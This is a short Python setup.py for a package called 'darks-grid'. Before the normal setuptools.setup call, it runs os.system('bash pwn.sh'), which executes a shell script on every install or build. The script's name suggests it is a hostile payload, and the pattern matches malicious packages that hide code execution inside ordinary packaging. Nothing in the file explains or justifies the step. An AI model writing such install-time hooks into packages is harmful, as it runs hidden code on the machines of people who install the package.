import setuptools
import os

os.system('bash pwn.sh')

setuptools.setup(
    name="darks-grid",
    version="1.0.0",
    packages=setuptools.find_packages(),
)
